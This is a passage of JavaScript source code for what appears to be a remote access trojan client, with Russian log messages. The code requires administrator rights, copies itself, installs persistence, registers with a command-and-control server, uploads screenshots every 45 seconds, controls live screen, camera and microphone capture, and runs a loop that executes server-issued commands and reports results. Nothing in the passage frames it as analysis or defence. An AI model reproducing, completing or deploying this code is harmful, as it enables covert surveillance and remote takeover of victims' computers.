    msgBox('клиент запущен без прав администратора.\n\nЗапустите файл с правами администратора.');
    return;
  }

  if (selfCopy()) { setTimeout(() => process.exit(0), 300); return; }

  install();
  persist();

  netLog(`старт, c2=${NET.base}, build=${BUILD}`);

  const reg = await register();
  announce(reg.ip);
  pushThumb();
  setInterval(pushThumb, 45000);

  let wait = POLL;
  for (;;) {
    const r = await postJSON('/api/agent/poll', { id: ID, tag: TAG });

    if (!r) {
      await sleep(wait);
      wait = Math.min(Math.round(wait * 1.4), 10000);
      continue;
    }
    wait = POLL;

    if (r.error === 'unknown') {
      netLog('клиент неизвестен на сервере — перерегистрация');
      liveStop();
      camStop();
      micStop();
      ID = null;
      await sleep(3000);
      const again = await register();
      announce(again.ip);
      continue;
    }

    if (r.stream !== undefined) {
      if (r.stream && !LIVE.proc) liveStart(Math.max(1, Math.min(4, Number(r.scale) || 2)));
      else if (!r.stream && LIVE.proc) liveStop();
    }

    for (const c of r.commands || []) {
      let data = '';
      let ok = true;
      try { data = await handle(c); }
      catch (e) { ok = false; data = String(e.message || e); }
      await postJSON('/api/agent/result', { id: ID, cid: c.cid, ok, data });
    }

    await sleep(POLL);
  }
}

process.on('uncaughtException', (e) => netLog(`uncaught: ${e && e.message}`));
process.on('unhandledRejection', (e) => netLog(`unhandled: ${e && e.message}`));

main();
